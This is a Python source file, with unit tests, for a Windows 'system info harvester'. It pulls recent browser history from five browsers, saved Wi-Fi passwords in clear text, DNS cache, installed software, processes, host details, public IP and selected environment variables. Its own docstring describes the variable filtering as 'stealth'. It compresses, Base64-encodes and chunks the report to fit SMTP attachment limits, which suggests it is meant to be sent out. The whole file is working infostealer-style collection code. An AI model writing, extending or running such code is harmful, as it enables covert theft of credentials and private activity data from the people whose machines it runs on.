#!/usr/bin/env python3
"""
Modular system info harvester (improvised version).

Improvements over original:
  - Pluggable collectors with availability checks
  - Multi-browser history (Chrome, Edge, Brave, Opera, Firefox)
  - Chrome DB lock workaround (copy on lock)
  - Locale‑agnostic Wi‑Fi parsing (netsh XML export fallback)
  - Installed software extraction from registry
  - PowerShell availability fallback for DNS cache
  - Selected environment variables only (stealth)
  - Dependency fallbacks (psutil, requests via urllib)
  - zlib compression + Base64, chunking for large logs
  - Pathlib everywhere
  - Proper timeouts and retries
"""

import base64
import logging
import os
import re
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import unittest
import zlib
from abc import ABC, abstractmethod
from datetime import datetime, timedelta
from pathlib import Path
from typing import List, Optional, Tuple
from unittest import mock
from xml.etree import ElementTree

WEBKIT_EPOCH_OFFSET_US = 11_644_473_600 * 1_000_000

# ----------------------------------------------------------------------
#  Configure minimal logging (off by default, enable for debugging)
# ----------------------------------------------------------------------
logging.basicConfig(level=logging.WARNING, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# ----------------------------------------------------------------------
#  Base collector
# ----------------------------------------------------------------------
class BaseCollector(ABC):
    """Abstract base for all information collectors."""
    def __init__(self, enabled: bool = True):
        self.enabled = enabled

    @abstractmethod
    def is_available(self) -> bool:
        """Check if this collector can run in the current environment."""
        ...

    @abstractmethod
    def collect(self) -> str:
        """Return collected data as a string, or empty on failure."""
        ...


# ----------------------------------------------------------------------
#  1. Host info (systeminfo + public IP)
# ----------------------------------------------------------------------
class HostInfoCollector(BaseCollector):
    def is_available(self) -> bool:
        # systeminfo is almost always available on Windows
        return True

    def collect(self) -> str:
        log = ''
        try:
            result = subprocess.run(
                ['systeminfo'],
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='replace',
                shell=False,
                timeout=30,
            )
            log += result.stdout + '\n'
        except Exception as e:
            log += f'Host info (systeminfo) failed: {e}\n'

        log += self._get_public_ip()
        return log

    def _get_public_ip(self) -> str:
        for url in ('https://api.ipify.org', 'https://ifconfig.me/ip'):
            try:
                try:
                    from requests import get
                    resp = get(url, timeout=5)
                    resp.raise_for_status()
                    ip = resp.text.strip()
                except ImportError:
                    import urllib.request
                    with urllib.request.urlopen(url, timeout=5) as resp:
                        ip = resp.read().decode('utf-8', errors='replace').strip()
                return f'Public IP: {ip}\n'
            except Exception as e:
                logger.debug('Public IP attempt failed: %s', e)
        return 'Public IP: unavailable\n'


# ----------------------------------------------------------------------
#  2. Browser history (multi‑browser, copy‑on‑lock)
# ----------------------------------------------------------------------
class BrowserHistoryCollector(BaseCollector):
    # Define supported browsers: (name, glob pattern for profile)
    BROWSERS = [
        ('Chrome',  r'~\AppData\Local\Google\Chrome\User Data\Default'),
        ('Edge',    r'~\AppData\Local\Microsoft\Edge\User Data\Default'),
        ('Brave',   r'~\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default'),
        ('Opera',   r'~\AppData\Roaming\Opera Software\Opera Stable\Default'),
        # Firefox uses places.sqlite, handled separately
    ]
    FIREFOX_PROFILE_GLOB = r'~\AppData\Roaming\Mozilla\Firefox\Profiles\*'

    def is_available(self) -> bool:
        return True  # always attempt; will return partial if nothing found

    def collect(self) -> str:
        log = '\nBrowser history:\n'
        found_any = False

        # Chromium‑based browsers
        for name, pattern in self.BROWSERS:
            profile_dir = Path(pattern).expanduser().resolve()
            history_db = next(
                (profile_dir / fname for fname in ('History', 'history') if (profile_dir / fname).is_file()),
                None,
            )
            if history_db is not None:
                found_any = True
                log += f'\n--- {name} ---\n'
                log += self._extract_chromium_history(history_db)

        # Firefox
        ff_profile_dirs = list(Path(self.FIREFOX_PROFILE_GLOB).expanduser().parent.glob('*'))
        for profile in ff_profile_dirs:
            places_db = profile / 'places.sqlite'
            if places_db.is_file():
                found_any = True
                log += f'\n--- Firefox ({profile.name}) ---\n'
                log += self._extract_firefox_history(places_db)

        if not found_any:
            log += 'No browser history found.\n'
        return log

    @staticmethod
    def _query_db_copy(db_path: Path, query: str, params: Tuple[object, ...]) -> List[Tuple[object, ...]]:
        """Copy an SQLite DB (and WAL/SHM sidecars if present) to a temp dir and query read-only."""
        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_root = Path(tmp_dir)
            copied_db = tmp_root / db_path.name
            shutil.copy2(db_path, copied_db)
            for suffix in ('-wal', '-shm'):
                sidecar = db_path.with_name(db_path.name + suffix)
                if sidecar.is_file():
                    try:
                        shutil.copy2(sidecar, tmp_root / sidecar.name)
                    except OSError:
                        pass
            conn = sqlite3.connect(f'{copied_db.resolve().as_uri()}?mode=ro', uri=True)
            try:
                cursor = conn.cursor()
                cursor.execute(query, params)
                return cursor.fetchall()
            finally:
                conn.close()

    def _extract_chromium_history(self, db_path: Path) -> str:
        log = ''
        try:
            threshold = datetime.now() - timedelta(minutes=30)
            threshold_webkit_micros = int(threshold.timestamp() * 1_000_000) + WEBKIT_EPOCH_OFFSET_US

            query = (
                'SELECT urls.url, MAX(visits.visit_time) '
                'FROM urls, visits '
                'WHERE urls.id = visits.url AND urls.hidden = 0 '
                'AND visits.visit_time IS NOT NULL '
                'AND visits.visit_time > ? '
                'GROUP BY urls.url '
                'ORDER BY MAX(visits.visit_time) DESC '
                'LIMIT 100'
            )
            for url, last_visit in self._query_db_copy(db_path, query, (threshold_webkit_micros,)):
                if last_visit is None:
                    continue
                unix_seconds = (last_visit - WEBKIT_EPOCH_OFFSET_US) / 1_000_000
                visit_time = datetime.fromtimestamp(unix_seconds)
                log += f'URL: {url}\n  Last Visit: {visit_time}\n'
        except sqlite3.OperationalError as e:
            log += f'Could not read database: {e}\n'
        except Exception as e:
            log += f'Unexpected error: {e}\n'
        return log

    def _extract_firefox_history(self, places_db: Path) -> str:
        log = ''
        try:
            threshold = datetime.now() - timedelta(minutes=30)
            threshold_micros = int(threshold.timestamp() * 1_000_000)

            query = (
                'SELECT url, last_visit_date FROM moz_places '
                'WHERE last_visit_date IS NOT NULL '
                'AND last_visit_date > ? '
                'ORDER BY last_visit_date DESC LIMIT 100'
            )
            for url, last_visit in self._query_db_copy(places_db, query, (threshold_micros,)):
                if last_visit is None:
                    continue
                visit_time = datetime.fromtimestamp(last_visit / 1_000_000)
                log += f'URL: {url}\n  Last Visit: {visit_time}\n'
        except Exception as e:
            log += f'Could not read Firefox history: {e}\n'
        return log

    @staticmethod
    def _is_db_locked(db_path: Path) -> bool:
        """Quick test: try querying sqlite_master; if operational error, assume locked."""
        try:
            conn = sqlite3.connect(str(db_path))
            try:
                conn.execute('SELECT 1 FROM sqlite_master LIMIT 1')
                return False
            finally:
                conn.close()
        except sqlite3.OperationalError:
            return True


# ----------------------------------------------------------------------
#  3. DNS cache (PowerShell with ipconfig fallback)
# ----------------------------------------------------------------------
class DNSCacheCollector(BaseCollector):
    def is_available(self) -> bool:
        return True  # fallback always works

    def collect(self) -> str:
        log = '\nDNS cache:\n'
        if self._powershell_available():
            ps_out = self._collect_powershell()
            if ps_out is not None:
                return log + ps_out
        return log + self._collect_ipconfig()

    def _powershell_available(self) -> bool:
        return bool(shutil.which('powershell') or shutil.which('pwsh'))

    def _collect_powershell(self) -> Optional[str]:
        ps_exe = shutil.which('powershell') or shutil.which('pwsh')
        if not ps_exe:
            return None
        try:
            result = subprocess.run(
                [
                    ps_exe,
                    '-NoProfile',
                    '-NonInteractive',
                    '-Command',
                    'Get-DnsClientCache | Format-Table -AutoSize',
                ],
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='replace',
                shell=False,
                timeout=10,
            )
            if result.returncode == 0:
                return result.stdout.strip() + '\n' if result.stdout.strip() else 'No DNS cache entries.\n'
            logger.debug('PowerShell DNS command exited %d: %s', result.returncode, result.stderr.strip())
            return None
        except Exception as e:
            logger.debug('PowerShell DNS collection failed: %s', e)
            return None

    def _collect_ipconfig(self) -> str:
        try:
            result = subprocess.run(
                ['ipconfig', '/displaydns'],
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='replace',
                shell=False,
                timeout=10,
            )
            if result.returncode != 0:
                err = result.stderr.strip() or f'exit code {result.returncode}'
                return f'ipconfig fallback failed: {err}\n'
            # Basic cleaning – just return the raw output
            return result.stdout if result.stdout.strip() else 'No DNS cache.\n'
        except Exception as e:
            return f'ipconfig fallback failed: {e}\n'


# ----------------------------------------------------------------------
#  4. Wi‑Fi profiles & passwords (locale‑agnostic via XML export)
# ----------------------------------------------------------------------
class WiFiCollector(BaseCollector):
    def is_available(self) -> bool:
        # netsh wlan works only if wireless adapter exists
        try:
            subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                           capture_output=True, shell=False, timeout=5)
            return True
        except Exception:
            return False

    def collect(self) -> str:
        log = '\nWiFi Information:\n'
        try:
            # Export all profiles to XML files in a temp directory
            tmp_dir = Path(tempfile.mkdtemp())
            subprocess.run(
                ['netsh', 'wlan', 'export', 'profile', 'folder=' + str(tmp_dir), 'key=clear'],
                capture_output=True, shell=False, timeout=15
            )
            for xml_file in tmp_dir.glob('*.xml'):
                try:
                    tree = ElementTree.parse(xml_file)
                    ns = {'w': 'http://www.microsoft.com/networking/WLAN/profile/v1'}
                    ssid = tree.find('.//w:name', ns).text
                    key = tree.find('.//w:keyMaterial', ns)
                    password = key.text if key is not None else 'No password'
                    log += f'WiFi ID = {ssid} | Password = {password}\n'
                except Exception:
                    log += f'Failed to parse {xml_file.name}\n'
                finally:
                    xml_file.unlink(missing_ok=True)
            tmp_dir.rmdir()
        except Exception as e:
            log += f'WiFi info error: {e}\n'
        return log


# ----------------------------------------------------------------------
#  5. Installed software (from registry, fast parsing)
# ----------------------------------------------------------------------
class InstalledSoftwareCollector(BaseCollector):
    REG_PATHS = [
        r'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall',
        r'HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall',
        r'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall',
    ]

    def is_available(self) -> bool:
        return True  # registry always available

    def collect(self) -> str:
        log = '\nInstalled Software:\n'
        software = set()

        for reg_path in self.REG_PATHS:
            try:
                result = subprocess.run(
                    ['reg', 'query', reg_path, '/s', '/f', 'DisplayName'],
                    capture_output=True,
                    text=True,
                    encoding='utf-8',
                    errors='replace',
                    shell=False,
                    timeout=15,
                )
                if result.returncode != 0 or not result.stdout:
                    continue
                # Extract DisplayName REG_SZ / REG_EXPAND_SZ value
                matches = re.findall(r'DisplayName\s+REG_(?:SZ|EXPAND_SZ)\s+(.+)', result.stdout)
                software.update(name.strip() for name in matches)
            except Exception:
                continue

        if software:
            log += '\n'.join(sorted(software)) + '\n'
        else:
            log += 'No installed software found.\n'
        return log


# ----------------------------------------------------------------------
#  6. Running processes (with optional psutil, fallback to tasklist)
# ----------------------------------------------------------------------
class RunningProcessesCollector(BaseCollector):
    def is_available(self) -> bool:
        return True  # tasklist fallback always works

    def collect(self) -> str:
        log = '\nRunning Processes:\n'
        if self._psutil_available():
            log += self._collect_psutil()
        else:
            log += self._collect_tasklist()
        return log

    def _psutil_available(self) -> bool:
        try:
            import psutil
            return True
        except ImportError:
            return False

    def _collect_psutil(self) -> str:
        try:
            import psutil
            lines = []
            for proc in psutil.process_iter(['pid', 'name', 'username']):
                try:
                    name = proc.info.get('name') or 'unknown'
                    pid = proc.info.get('pid')
                    username = proc.info.get('username') or 'N/A'
                    lines.append(f'{name} (PID: {pid}, User: {username})')
                except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                    continue
            return '\n'.join(lines) + '\n'
        except Exception as e:
            return f'psutil error: {e}\n'

    def _collect_tasklist(self) -> str:
        try:
            result = subprocess.run(
                ['tasklist', '/V', '/FO', 'CSV', '/NH'],
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='replace',
                shell=False,
                timeout=10,
            )
            if result.returncode != 0:
                err = result.stderr.strip() or f'exit code {result.returncode}'
                return f'tasklist failed: {err}\n'
            return result.stdout
        except Exception as e:
            return f'tasklist failed: {e}\n'


# ----------------------------------------------------------------------
#  7. Environment variables (filtered for stealth)
# ----------------------------------------------------------------------
class EnvironmentCollector(BaseCollector):
    # Only collect these variables (add/remove as needed)
    INTERESTING_VARS = [
        'ALLUSERSPROFILE', 'APPDATA', 'COMPUTERNAME', 'HOMEDRIVE',
        'HOMEPATH', 'LOCALAPPDATA', 'LOGONSERVER', 'NUMBER_OF_PROCESSORS',
        'OS', 'PATH', 'PATHEXT', 'PROCESSOR_ARCHITECTURE', 'PROCESSOR_IDENTIFIER',
        'PROCESSOR_LEVEL', 'PROCESSOR_REVISION', 'PSModulePath',
        'PUBLIC', 'SESSIONNAME', 'SystemDrive', 'SystemRoot',
        'TEMP', 'TMP', 'USERDNSDOMAIN', 'USERDOMAIN', 'USERNAME',
        'USERPROFILE', 'WINDIR',
    ]

    def is_available(self) -> bool:
        return True

    def collect(self) -> str:
        log = '\nEnvironment Variables:\n'
        for var in self.INTERESTING_VARS:
            value = os.environ.get(var)
            if value is not None:
                log += f'{var}={value}\n'
        return log


# ----------------------------------------------------------------------
#  Orchestrator: fetch_info
# ----------------------------------------------------------------------
def fetch_info(output_path: str, max_chunk_bytes: int = 900_000) -> List[str]:
    """
    Run all enabled collectors, compress, base64‑encode, and optionally
    split into chunks. Returns a list of file paths (one if no split).

    Args:
        output_path: Base path for the output file (without chunk suffix).
        max_chunk_bytes: Max size for a single chunk. Default ~900 KB to stay
                         under SMTP attachment limits.

    Returns:
        List of file path strings representing the written chunk(s).
    """
    if max_chunk_bytes <= 0:
        raise ValueError('max_chunk_bytes must be positive')
    # Instantiate collectors – toggle enabled=True/False as needed
    collectors: List[BaseCollector] = [
        HostInfoCollector(),
        BrowserHistoryCollector(),
        DNSCacheCollector(),
        WiFiCollector(),
        InstalledSoftwareCollector(),
        RunningProcessesCollector(),
        EnvironmentCollector(),
    ]

    log = ''
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    log += f'=== System Report {timestamp} ===\n'

    for collector in collectors:
        if not collector.enabled:
            continue
        try:
            if collector.is_available():
                log += collector.collect()
            else:
                log += f'\n[{collector.__class__.__name__}] skipped – unavailable.\n'
        except Exception as e:
            log += f'\n[{collector.__class__.__name__}] error: {e}\n'

    # Compress and encode
    compressed = zlib.compress(log.encode('utf-8'), level=9)
    encoded = base64.b64encode(compressed).decode()

    # Chunking
    base_path = Path(output_path)
    base_path.parent.mkdir(parents=True, exist_ok=True)
    if len(encoded) <= max_chunk_bytes:
        chunk_paths = [base_path]
        with open(base_path, 'w', encoding='utf-8') as f:
            f.write(encoded)
    else:
        chunk_paths = []
        for i in range(0, len(encoded), max_chunk_bytes):
            chunk = encoded[i:i+max_chunk_bytes]
            chunk_path = base_path.with_name(f'{base_path.stem}_part{i//max_chunk_bytes + 1}{base_path.suffix}')
            with open(chunk_path, 'w', encoding='utf-8') as f:
                f.write(chunk)
            chunk_paths.append(chunk_path)

    logger.info('Report saved to %d file(s)', len(chunk_paths))
    return [str(p) for p in chunk_paths]


# ----------------------------------------------------------------------
#  Test helper (if run directly)
# ----------------------------------------------------------------------
def test():
    """Minimal test: collect, reassemble all chunks, decode, and clean up temp files."""
    test_path = str(Path(tempfile.gettempdir()) / 'test_sysinfo.txt')
    chunks: List[str] = []
    try:
        chunks = fetch_info(test_path)
        print(f'Generated {len(chunks)} chunk(s).')

        raw = ''.join(Path(chunk_path).read_text(encoding='utf-8') for chunk_path in chunks)
        try:
            decompressed = zlib.decompress(base64.b64decode(raw)).decode('utf-8')
            print(decompressed)
        except Exception as e:
            print(f'Decoding failed: {e}')
    finally:
        for chunk_path in chunks:
            Path(chunk_path).unlink(missing_ok=True)


class ComInfoUnitTests(unittest.TestCase):
    """Unit tests using local temp files and mocks (no network or live system writes)."""

    def test_chromium_webkit_epoch_and_locked_db_copy(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            profile_dir = root / 'Default'
            profile_dir.mkdir(parents=True)
            db_path = profile_dir / 'History'

            recent_dt = datetime.now() - timedelta(minutes=5)
            old_dt = datetime.now() - timedelta(days=2)
            recent_webkit = int(recent_dt.timestamp() * 1_000_000) + WEBKIT_EPOCH_OFFSET_US
            old_webkit = int(old_dt.timestamp() * 1_000_000) + WEBKIT_EPOCH_OFFSET_US

            conn = sqlite3.connect(str(db_path))
            conn.execute('CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, hidden INTEGER)')
            conn.execute('CREATE TABLE visits (id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER)')
            conn.execute("INSERT INTO urls (id, url, hidden) VALUES (1, 'https://lab.local/recent', 0)")
            conn.execute("INSERT INTO urls (id, url, hidden) VALUES (2, 'https://lab.local/old', 0)")
            conn.execute('INSERT INTO visits (id, url, visit_time) VALUES (1, 1, ?)', (recent_webkit,))
            conn.execute('INSERT INTO visits (id, url, visit_time) VALUES (2, 2, ?)', (old_webkit,))
            conn.commit()
            # Keep an exclusive transaction open to simulate a browser lock
            conn.execute('BEGIN EXCLUSIVE')

            try:
                collector = BrowserHistoryCollector()
                output = collector._extract_chromium_history(db_path)
            finally:
                conn.rollback()
                conn.close()

            self.assertIn('https://lab.local/recent', output)
            self.assertNotIn('https://lab.local/old', output)

    def test_firefox_history_temp_copy_and_null_visit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            places_db = Path(tmp) / 'places.sqlite'
            recent_micros = int((datetime.now() - timedelta(minutes=5)).timestamp() * 1_000_000)
            conn = sqlite3.connect(str(places_db))
            conn.execute('CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT, last_visit_date INTEGER)')
            conn.execute("INSERT INTO moz_places (id, url, last_visit_date) VALUES (1, 'https://ff.local/ok', ?)", (recent_micros,))
            conn.execute("INSERT INTO moz_places (id, url, last_visit_date) VALUES (2, 'https://ff.local/null', NULL)")
            conn.commit()
            conn.execute('BEGIN EXCLUSIVE')

            try:
                output = BrowserHistoryCollector()._extract_firefox_history(places_db)
            finally:
                conn.rollback()
                conn.close()

            self.assertIn('https://ff.local/ok', output)
            self.assertNotIn('https://ff.local/null', output)

    def test_dns_powershell_failure_falls_back_to_ipconfig(self) -> None:
        collector = DNSCacheCollector()
        with mock.patch('com_info.shutil.which', side_effect=lambda cmd: cmd if cmd in ('powershell', 'ipconfig') else None), \
             mock.patch('com_info.subprocess.run', side_effect=[
                 subprocess.CompletedProcess(['powershell'], 1, stdout='', stderr='denied'),
                 subprocess.CompletedProcess(['ipconfig', '/displaydns'], 0, stdout='localhost.local\n', stderr=''),
             ]):
            out = collector.collect()
        self.assertIn('localhost.local', out)

    def test_installed_software_reg_sz_and_expand_sz(self) -> None:
        sample_out = (
            '    DisplayName    REG_SZ    App One\n'
            '    DisplayName    REG_EXPAND_SZ    App Two\n'
        )
        with mock.patch('com_info.subprocess.run', return_value=subprocess.CompletedProcess(['reg'], 0, stdout=sample_out, stderr='')):
            out = InstalledSoftwareCollector().collect()
        self.assertIn('App One', out)
        self.assertIn('App Two', out)

    def test_running_processes_tasklist_nonzero_exit(self) -> None:
        collector = RunningProcessesCollector()
        with mock.patch.object(collector, '_psutil_available', return_value=False), \
             mock.patch('com_info.subprocess.run', return_value=subprocess.CompletedProcess(['tasklist'], 1, stdout='', stderr='failed')):
            out = collector.collect()
        self.assertIn('tasklist failed: failed', out)

    def test_host_info_public_ip_urllib_fallback(self) -> None:
        fake_resp = mock.MagicMock()
        fake_resp.__enter__.return_value = fake_resp
        fake_resp.read.return_value = b'192.0.2.55\n'
        with mock.patch.dict(sys.modules, {'requests': None}), \
             mock.patch('urllib.request.urlopen', return_value=fake_resp):
            out = HostInfoCollector()._get_public_ip()
        self.assertEqual(out, 'Public IP: 192.0.2.55\n')

    def test_fetch_info_multichunk_and_validation(self) -> None:
        with self.assertRaises(ValueError):
            fetch_info('unused.txt', max_chunk_bytes=0)

        with tempfile.TemporaryDirectory() as tmp:
            out_path = Path(tmp) / 'nested' / 'report.txt'
            with mock.patch.object(HostInfoCollector, 'collect', return_value='HOST_OK ' * 50), \
                 mock.patch.object(BrowserHistoryCollector, 'collect', return_value=''), \
                 mock.patch.object(DNSCacheCollector, 'collect', return_value=''), \
                 mock.patch.object(WiFiCollector, 'is_available', return_value=False), \
                 mock.patch.object(InstalledSoftwareCollector, 'collect', return_value=''), \
                 mock.patch.object(RunningProcessesCollector, 'collect', return_value=''), \
                 mock.patch.object(EnvironmentCollector, 'collect', return_value=''):
                chunks = fetch_info(str(out_path), max_chunk_bytes=20)
            self.assertGreater(len(chunks), 1)
            raw = ''.join(Path(p).read_text(encoding='utf-8') for p in chunks)
            decoded = zlib.decompress(base64.b64decode(raw)).decode('utf-8')
            self.assertIn('HOST_OK', decoded)


if __name__ == '__main__':
    if '--test' in sys.argv[1:]:
        sys.argv = [arg for arg in sys.argv if arg != '--test']
        unittest.main(verbosity=2)
    else:
        test()